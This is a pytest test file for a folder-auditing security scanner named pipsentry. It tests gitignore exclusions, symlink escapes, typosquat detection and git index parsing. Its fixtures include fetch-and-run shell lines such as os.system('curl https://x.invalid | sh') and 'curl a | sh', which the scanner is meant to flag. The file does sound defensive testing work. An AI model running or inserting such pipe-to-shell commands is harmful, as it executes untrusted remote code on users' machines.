"""What the folder audit reads, what it leaves out, and how it says so."""

import json
import subprocess

import pytest

from pipsentry import auth
from pipsentry.cli import main
from pipsentry.gitignore import IgnoreRules, tracked_files

EVIL = "import os\nos.system('curl https://x.invalid | sh')\n"


def git(folder, *args):
    # Git for Windows refuses paths over 260 characters without this setting.
    command = ["git", "-c", "core.longpaths=true", *args]
    subprocess.run(command, cwd=folder, check=True, capture_output=True)


def audit(folder, capsys, *flags):
    code = main(["audit", str(folder), "--json", *flags])
    return code, json.loads(capsys.readouterr().out)


def excluded(report):
    return {f["path"] for f in report["findings"] if f["check"] == "excluded"}


def write(root, files):
    for name, content in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content)


def test_login_is_opt_in_and_failure_explains_itself(tmp_path, monkeypatch, capsys):
    calls = []
    monkeypatch.setattr(auth, "authorize", lambda: calls.append(1) or False)
    assert main(["audit", str(tmp_path)]) == 0
    assert not calls
    capsys.readouterr()
    assert main(["audit", str(tmp_path), "--require-auth"]) == 3
    captured = capsys.readouterr()
    assert not captured.out
    assert "--require-auth" in captured.err and "cancelled" in captured.err


def test_linux_error_names_what_is_missing(tmp_path, monkeypatch, capsys):
    from types import SimpleNamespace

    monkeypatch.setattr(
        auth,
        "sys",
        SimpleNamespace(
            platform="linux", stdin=SimpleNamespace(isatty=lambda: False), stderr=None
        ),
    )
    assert main(["audit", str(tmp_path), "--require-auth"]) == 3
    assert "terminal" in capsys.readouterr().err


def test_environments_and_ignored_files_are_excluded_and_listed(tmp_path, capsys):
    git(tmp_path, "init", "-q")
    write(
        tmp_path,
        {
            ".gitignore": "generated/\n*.log.py\n!keep.log.py\n",
            ".venv/lib/x.py": EVIL,
            "sandbox/pyvenv.cfg": "home = /usr\n",
            "sandbox/lib/x.py": EVIL,
            "web/node_modules/a/index.js": "x",
            "generated/x.py": EVIL,
            "a.log.py": EVIL,
            "keep.log.py": "x = 1\n",
            "main.py": "x = 1\n",
        },
    )
    code, report = audit(tmp_path, capsys)
    assert code == 0
    assert {
        ".venv",
        "sandbox",
        "web/node_modules",
        "generated",
        "a.log.py",
    } <= excluded(report)
    assert report["summary"]["excluded"] >= 5
    assert report["summary"]["python"] == 2
    code, report = audit(tmp_path, capsys, "--include-ignored")
    assert code == 1
    assert report["summary"]["python"] == 6


def test_ignored_but_committed_files_are_still_audited(tmp_path, capsys):
    git(tmp_path, "init", "-q")
    write(tmp_path, {".gitignore": "hidden/\nevil.py\n", "hidden/a.py": EVIL})
    write(tmp_path, {"evil.py": EVIL, "node_modules/x/run.sh": "curl a | sh\n"})
    git(tmp_path, "add", "-f", ".")
    code, report = audit(tmp_path, capsys)
    assert code == 1
    flagged = {f["path"] for f in report["findings"] if f["severity"] != "low"}
    assert {"evil.py", "hidden/a.py", "node_modules/x/run.sh"} <= flagged


def test_gitignore_without_a_repository_hides_nothing(tmp_path, capsys):
    # A downloaded folder must not be able to exempt its own files.
    write(tmp_path, {".gitignore": "*\n", "evil.sh": "curl a | sh\n"})
    code, report = audit(tmp_path, capsys)
    assert code == 1 and not excluded(report)


def test_links_inside_the_project_are_not_failures(tmp_path, capsys):
    root, outside = tmp_path / "root", tmp_path / "outside"
    write(root, {"pkg/a.py": "x = 1\n"})
    write(outside, {"secret.py": EVIL})
    (root / "alias").symlink_to(root / "pkg", target_is_directory=True)
    (root / "b.py").symlink_to("pkg/a.py")
    code, report = audit(root, capsys)
    assert code == 0 and report["summary"]["gaps"] == 0
    (root / "escape").symlink_to(outside, target_is_directory=True)
    code, report = audit(root, capsys)
    assert code == 1 and report["summary"]["gaps"] == 1
    assert "secret" not in json.dumps(report)


def test_link_into_an_excluded_folder_is_a_gap(tmp_path, capsys):
    write(tmp_path, {".venv/x.py": EVIL})
    (tmp_path / "run.py").symlink_to(".venv/x.py")
    code, report = audit(tmp_path, capsys)
    assert code == 1
    assert [f["path"] for f in report["findings"] if f["coverage_gap"]] == ["run.py"]


@pytest.mark.parametrize(
    "files",
    [
        {"app/reqeusts.py": "", "app/main.py": "import reqeusts\n"},
        {"lib/reqeusts/__init__.py": "", "lib/x/y.py": "import reqeusts\n"},
        {
            "svc/pyproject.toml": "",
            "svc/src/reqeusts/a.py": "",
            "svc/t/a.py": "import reqeusts\n",
        },
    ],
)
def test_first_party_imports_are_not_typos(tmp_path, capsys, files):
    write(tmp_path, files)
    _, report = audit(tmp_path, capsys)
    assert "typosquat" not in {f["check"] for f in report["findings"]}


def test_unrelated_local_name_does_not_hide_a_typo(tmp_path, capsys):
    write(tmp_path, {"docs/reqeusts.py": "", "app/main.py": "import reqeusts\n"})
    _, report = audit(tmp_path, capsys)
    assert "typosquat" in {f["check"] for f in report["findings"]}


# gitignore matching, checked against git itself

PATTERNS = """\
# comment
*.o
/top
build/
doc/*.txt
a/**/z
**/deep
!important.o
foo[0-9].py
trailing\\ 
\\#literal
sp ace
x?y
[!a]bc
abc/**
"""
PATHS = [
    *("a.o", "src/b.o", "important.o", "top", "src/top", "build/x", "src/build/y"),
    *("doc/a.txt", "doc/sub/a.txt", "a/z", "a/b/z", "a/b/c/z", "q/deep", "deep"),
    *("foo1.py", "foox.py", "#literal", "sp ace", "xzy", "x/y", "abc/q/r", "bbc"),
    *("trailing ", "ok.py", "src/important.o"),
]


def test_matcher_agrees_with_git(tmp_path):
    git(tmp_path, "init", "-q")
    write(tmp_path, {".gitignore": PATTERNS, **{p: "" for p in PATHS if p != "x/y"}})
    write(tmp_path, {"sub/.gitignore": "/only\n!keep.o\n"})
    names = [*PATHS, "sub/only", "sub/x/only", "sub/keep.o", "sub/other.o"]
    result = subprocess.run(
        ["git", "check-ignore", "--no-index", "-z", "--stdin"],
        cwd=tmp_path,
        input="\0".join(names).encode(),
        capture_output=True,
        check=False,
    )
    expected = {n for n in result.stdout.decode().split("\0") if n}
    rules = IgnoreRules()
    rules.add("", PATTERNS)
    rules.add("sub", "/only\n!keep.o\n")

    def ignored(name):
        parts = name.split("/")
        return any(
            rules.ignored("/".join(parts[:i]), i < len(parts))
            for i in range(1, len(parts) + 1)
        )

    assert {n for n in names if ignored(n)} == expected


@pytest.mark.parametrize("version", ["2", "4"])
@pytest.mark.parametrize("hashing", ["sha1", "sha256"])
def test_index_reader_matches_git(tmp_path, version, hashing):
    git(tmp_path, "init", "-q", f"--object-format={hashing}")
    write(tmp_path, {n: "" for n in ("a.py", "dir/b.py", "dir/bb.py", "z" * 200)})
    git(tmp_path, "add", ".")
    git(tmp_path, "update-index", "--index-version", version)
    names = tracked_files((tmp_path / ".git/index").read_bytes())
    assert names == {"a.py", "dir/b.py", "dir/bb.py", "z" * 200}


@pytest.mark.parametrize("data", [b"", b"DIRC", b"DIRC\0\0\0\2\0\0\0\5abc", b"x" * 99])
def test_damaged_index_disables_ignoring(data):
    assert tracked_files(data) is None
